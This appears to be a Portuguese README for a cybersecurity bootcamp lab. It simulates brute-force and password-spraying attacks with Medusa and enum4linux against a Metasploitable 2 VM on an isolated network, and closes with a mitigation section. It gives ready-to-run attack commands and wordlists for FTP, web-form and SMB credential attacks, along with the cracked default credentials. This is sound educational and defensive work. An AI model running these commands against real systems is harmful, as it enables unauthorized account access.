# Simulação de Ataques de Força Bruta e Mitigação com Kali Linux e Medusa

Projeto prático desenvolvido para o desafio da **DIO (Santander Cybersecurity)** com o objetivo de simular ataques de força bruta e *password spraying* em ambiente controlado, validar acessos obtidos e documentar vulnerabilidades e medidas de prevenção.

> **Aviso Ético:** Todas as atividades e testes registrados neste repositório foram realizados exclusivamente em um ambiente de laboratório isolado (*VirtualBox Host-Only*) com fins estritamente educacionais. Nunca execute testes de intrusão em sistemas sem autorização prévia e explícita.

---

## Sumário

- [Objetivos do Projeto](#-objetivos-do-projeto)
- [Arquitetura do Ambiente de Laboratório](#-arquitetura-do-ambiente-de-laboratório)
- [Estrutura do Repositório](#-estrutura-do-repositório)
- [Cenários Executados](#-cenários-executados)
  - [1. Força Bruta em FTP](#1-força-bruta-em-ftp)
  - [2. Automação em Formulário Web (DVWA)](#2-automação-em-formulário-web-dvwa)
  - [3. Enumeração e Password Spraying em SMB](#3-enumeração-e-password-spraying-em-smb)
- [Medidas de Mitigação e Prevenção](#-medidas-de-mitigação-e-prevenção)
- [Referências](#-referências)

---

## Objetivos do Projeto

- Configurar um laboratório isolado com máquinas virtuais (**Kali Linux** e **Metasploitable 2**).
- Compreender na prática o funcionamento de ataques de força bruta e *password spraying* contra serviços distintos (**FTP**, **HTTP/Web** e **SMB**).
- Utilizar ferramentas de enumeração e auditoria de credenciais (**Medusa**, **enum4linux**, **ftp** e **smbclient**).
- Validar acessos bem-sucedidos, identificar falsos positivos e propor contramedidas de segurança defensiva.

---

## Arquitetura do Ambiente de Laboratório

O ambiente foi montado no **Oracle VirtualBox** utilizando rede isolada do tipo **Host-Only** (`192.168.56.0/24`), garantindo comunicação entre as VMs sem exposição à rede externa:

| Função | Sistema / VM | Endereço IP | Principais Ferramentas / Serviços |
| :--- | :--- | :--- | :--- |
| **Host** | Windows | `192.168.56.1` | Oracle VirtualBox |
| **Atacante** | Kali Linux | `192.168.56.102` | `medusa` v2.3, `enum4linux` v0.9.1, `ftp`, `smbclient` |
| **Alvo** | Metasploitable 2 | `192.168.56.101` | `vsFTPd 2.3.4`, DVWA (`Apache/PHP`), `Samba 3.0.20-Debian` |

---

## Estrutura do Repositório

```text
.
├── README.md
├── evidencias/
│   ├── aula-pratica-1-ftp.txt
│   ├── aula-pratica-2-dvwa.txt
│   └── aula-pratica-3-smb.txt
└── wordlists/
    ├── users.txt
    ├── pass.txt
    ├── smb_users.txt
    └── senhas_spray.txt
```

- [`wordlists/`](./wordlists): listas simples de usuários e senhas criadas durante os testes.
- [`evidencias/`](./evidencias): logs completos das execuções no terminal do Kali Linux (incluindo a saída completa do `enum4linux`).

---

## Cenários Executados

### 1. Força Bruta em FTP

**Alvo:** `192.168.56.101` (serviço `vsFTPd 2.3.4`)  
**Evidência completa:** [evidencias/aula-pratica-1-ftp.txt](./evidencias/aula-pratica-1-ftp.txt)

#### Preparação das wordlists

Foram criadas duas wordlists simples no Kali Linux ([users.txt](./wordlists/users.txt) e [pass.txt](./wordlists/pass.txt)):

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nquerty\nmsfadmin" > pass.txt
```

#### Execução do ataque

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

- `-h`: IP do host alvo.
- `-U` / `-P`: arquivos com listas de usuários e senhas.
- `-M ftp`: módulo FTP do Medusa.
- `-t 6`: número de threads simultâneas.

#### Resultado e validação

O Medusa identificou a credencial válida:

```text
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

A validação foi feita conectando-se diretamente ao serviço FTP:

```bash
ftp 192.168.56.101
# Usuário: msfadmin | Senha: msfadmin
# Resposta: 230 Login successful.
```

---

### 2. Automação em Formulário Web (DVWA)

**Alvo:** `http://192.168.56.101/dvwa/login.php`  
**Evidência completa:** [evidencias/aula-pratica-2-dvwa.txt](./evidencias/aula-pratica-2-dvwa.txt)

#### Comando executado

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE '/dvwa/login.php' \
  -m FORM 'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

#### Análise do resultado (Lição Aprendida: Falsos Positivos)

Durante a execução com `-M http`, o Medusa v2.3 exibiu avisos de parâmetros inválidos para esse módulo (`WARNING: Invalid method: PAGE`, `WARNING: Invalid method: FORM`, `WARNING: Invalid method: FAIL=Login failed`) e reportou múltiplas combinações incorretas como `[SUCCESS]` (por exemplo `user:123456` e `msfadmin:querty`).

**Pontos técnicos observados:**
1. O módulo `http` realiza autenticação HTTP básica/digest; para formulários HTML (`POST`), o módulo específico no Medusa é o `web-form` (utilizando parâmetros no formato `-m FORM:...` e `-m DENY-SIGNAL:...` / `-m ALLOW-SIGNAL:...`).
2. Aplicações web como o DVWA também podem utilizar redirecionamentos HTTP `302` e tokens anti-CSRF (`user_token`), exigindo inspeção da requisição e validação manual para confirmar se uma credencial marcada pela ferramenta realmente autentica na aplicação.

---

### 3. Enumeração e Password Spraying em SMB

**Alvo:** `192.168.56.101` (`Samba 3.0.20-Debian` / `METASPLOITABLE`)  
**Evidência completa:** [evidencias/aula-pratica-3-smb.txt](./evidencias/aula-pratica-3-smb.txt)

#### Fase 1 — Enumeração com `enum4linux`

Antes de testar senhas, foi realizada a enumeração completa do serviço SMB:

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

Principais informações obtidas na enumeração:
- **Sessão nula habilitada:** o servidor aceitou conexão anônima (`username ''`, `password ''`).
- **Política de senhas fraca:** `Account Lockout Threshold: None` (sem bloqueio por tentativas), `Password Complexity: Disabled` e `Minimum Password Length: 0`.
- **Enumeração de usuários (RPC / RID Cycling):** descoberta de contas válidas do sistema, como `user`, `msfadmin`, `service` e `root`.
- **Compartilhamentos expostos:** `print$`, `tmp` (com acesso de listagem permitido), `opt`, `IPC$` e `ADMIN$`.

#### Fase 2 — Password Spraying com Medusa

Com base nos usuários enumerados, foram criadas as wordlists [smb_users.txt](./wordlists/smb_users.txt) e [senhas_spray.txt](./wordlists/senhas_spray.txt):

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "123456\npassword\nWelcome123\nmsfadmin" > senhas_spray.txt
```

> **Observação sobre o log original:** na execução registrada em [evidencias/aula-pratica-3-smb.txt](./evidencias/aula-pratica-3-smb.txt), faltou o `n` antes de `password` no `echo -e`, fazendo a primeira linha da wordlist ficar como `n123456\password`. Ainda assim, o *password spraying* prosseguiu normalmente com as demais entradas (`Welcome123` e `msfadmin`).

Comando utilizado (com paralelismo controlado para reduzir ruído e risco de bloqueio em cenários reais):

```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

#### Resultado e validação

O Medusa encontrou acesso válido ao compartilhamento administrativo:

```text
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

A credencial foi validada via `smbclient`, confirmando a listagem dos compartilhamentos incluindo o diretório pessoal `msfadmin`:

```bash
smbclient -L //192.168.56.101 -U msfadmin
```

---

## Medidas de Mitigação e Prevenção

Abaixo estão recomendações práticas para corrigir as fragilidades observadas no laboratório:

### Controles Gerais de Autenticação
- **Política de senhas fortes:** exigir comprimento mínimo adequado, complexidade e bloquear senhas padrão ou iguais ao nome de usuário (como `msfadmin:msfadmin`).
- **Bloqueio de conta (*Account Lockout*) e *Rate Limiting*:** limitar tentativas consecutivas inválidas por usuário e por IP, mitigando tanto força bruta quanto *password spraying*.
- **Monitoramento e bloqueio automatizado:** implementar ferramentas como **Fail2ban** e centralizar logs de autenticação em um SIEM para alertar picos de falhas de login.
- **Autenticação Multifator (MFA):** adotar MFA sempre que suportado, reduzindo o impacto de senhas vazadas ou fracas.

### Mitigações para FTP
- **Substituir FTP por SFTP ou FTPS:** o protocolo FTP trafega credenciais e dados em texto claro na rede.
- **Restringir acesso de rede:** limitar o serviço por firewall apenas a IPs autorizados ou VPN.
- **Desabilitar contas desnecessárias:** remover usuários padrão e limitar permissões de shell para contas de transferência de arquivos.

### Mitigações para Aplicações Web (DVWA / Login)
- **Proteção contra automação:** implementar atraso progressivo (*exponential backoff*), *rate limiting* no endpoint de login e desafios **CAPTCHA** após múltiplas falhas.
- **Tokens anti-CSRF e validação robusta:** garantir uso e validação correta de tokens em formulários e evitar mensagens de erro que facilitem enumeração de usuários.
- **WAF (Web Application Firewall):** filtrar padrões automatizados de enumeração e força bruta.

### Mitigações para SMB / Samba
- **Desabilitar sessões nulas (*Null Sessions*):** impedir acesso anônimo para enumeração de usuários, grupos e compartilhamentos (`restrict anonymous = 2` no Samba).
- **Desativar SMBv1 e atualizar o serviço:** versões antigas como `Samba 3.0.20` possuem vulnerabilidades críticas conhecidas além de fragilidades de configuração.
- **Princípio do menor privilégio e segmentação:** restringir compartilhamentos como `ADMIN$` e `tmp`, aplicando regras de firewall nas portas `139` e `445` para que não fiquem expostas além do estritamente necessário.

---

## Referências

- [Kali Linux — Documentação Oficial](https://www.kali.org/)
- [Medusa — Documentação Oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA — Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Nmap — Manual Oficial](https://nmap.org/book/)
